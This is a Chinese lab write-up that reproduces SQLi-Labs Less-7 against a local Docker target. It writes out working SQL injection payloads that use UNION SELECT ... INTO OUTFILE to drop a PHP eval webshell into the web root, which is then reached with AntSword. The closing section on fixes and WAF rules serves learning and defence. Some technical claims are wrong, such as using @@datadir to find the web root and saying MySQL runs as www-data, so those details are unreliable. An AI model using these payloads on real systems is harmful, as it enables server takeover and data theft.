# 漏洞复现报告：SQLi-Labs Less-7 – UNION 注入 + INTO OUTFILE 写文件

## 1. 漏洞概述

- **漏洞类型**：SQL 注入 – 单引号 + 双括号闭合，UNION 联合查询 + 文件写入
- **风险等级**：严重（可从数据泄露升级为 Getshell）
- **影响范围**：MySQL 用户拥有 `FILE` 权限、且 `secure_file_priv` 未限制写入目录的 PHP + MySQL 应用

## 2. 环境说明

- **靶机**：Docker + `acgpiano/sqli-labs`（8080 端口映射）
- **攻击机**：本机（浏览器 + Burp Suite）
- **辅助工具**：浏览器地址栏、HackBar、蚁剑（可选，用于连接写入的 Webshell）

## 3. 漏洞原理分析

Less-7 后端 SQL 结构为：

```
sql = "SELECT * FROM users WHERE id=(('id')) LIMIT 0,1";
```

注入点为 `id` 参数，闭合方式是 `'))`。由于页面无回显位（成功时只显示 `You are in.... Use outfile......`），常规做法是走 `INTO OUTFILE` 把查询结果写到 Web 目录，再通过浏览器访问落地的文件。

**前提条件**（缺一不可）：
- 数据库用户拥有 `FILE` 权限
- `SHOW VARIABLES LIKE 'secure_file_priv'` 返回空值或 Web 目录
- 已知 Web 根目录绝对路径（如 `/var/www/html/`）
- MySQL 进程对该目录有写权限

## 4. 复现步骤

### 4.1 判断闭合方式

依次测试：

```
?id=1' → 报错
?id=1') → 报错
?id=1')) → 报错
?id=1')) --+ → 正常（You are in...）
```

确认闭合为 `'))` + 注释 `--+`。

### 4.2 探测列数
```
?id=1')) ORDER BY 3 --+
?id=1')) ORDER BY 4 --+ ← 报错，说明 3 列
```

### 4.3 写入 Webshell

```
?id=-1')) UNION SELECT 1,2,'<?php @eval($_POST["cmd"]);?>' INTO OUTFILE '/var/www/html/shell.php' --+
```

注意：`acgpiano/sqli-labs` 镜像中 Web 根目录通常是 `/var/www/html/`，可用以下 payload 先确认绝对路径：

```
?id=-1')) UNION SELECT 1,2,@@datadir --+
```

### 4.4 验证落地

浏览器访问：

```
http://127.0.0.1:8080/shell.php
```

空白页 = 文件已写入且可解析。用蚁剑连接 `http://127.0.0.1:8080/shell.php`，密码 `cmd`，可拿到 Web 目录权限。

### 4.5 验证原理

`INTO OUTFILE` 是 MySQL 的原生语法，会把 `UNION SELECT` 的结果集第三列（即 Webshell 字符串）写入指定路径。由于 MySQL 服务进程以 `www-data` 身份运行，只要目录可写就能落地。

## 5. 风险分析

- 一旦 `FILE` 权限 + `secure_file_priv` 双放开，注入可直接升级为 **Getshell**
- 可写入 `.htaccess`、`.user.ini`、计划任务等多种持久化文件
- 真实环境中若 CMS 上传目录可写，攻击面进一步扩大

## 6. 修复建议

- **根本修复**：`PreparedStatement` 参数化查询，杜绝拼接
- **权限收敛**：数据库账号移除 `FILE` 权限，仅保留 `SELECT/INSERT/UPDATE`
- **配置加固**：`my.cnf` 中设置 `secure_file_priv=/tmp/mysql_export/`（限定目录）或 `NULL`（完全禁用）
- **目录隔离**：Web 根目录对 MySQL 进程设为只读
- **WAF 规则**：拦截 `INTO OUTFILE`、`@@datadir`、`LOAD_FILE` 等关键字

## 7. 排错记录

| 现象 | 原因 | 解决 |
|------|------|------|
| `You have an error...` 写入失败 | 闭合方式错 | 确认为 `'))` |
| `Access denied for user...FILE` | 无 FILE 权限 | `GRANT FILE ON *.* TO 'user'@'localhost'` |
| 文件写了但访问 404 | 路径不在 Web 根 | 用 `@@datadir` 反推路径 |
| 访问显示源码不解析 | PHP 未启用 或 后缀错 | 确认 `.php` 后缀 + Apache 解析 PHP |

## 8. 参考资料

- [MySQL INTO OUTFILE 官方文档](https://dev.mysql.com/doc/refman/8.0/en/select-into.html)
- [MySQL secure_file_priv 说明](https://dev.mysql.com/doc/refman/8.0/en/server-system-variables.html#sysvar_secure_file_priv)
- SQLi-Labs 源码 `Less-7/index.php`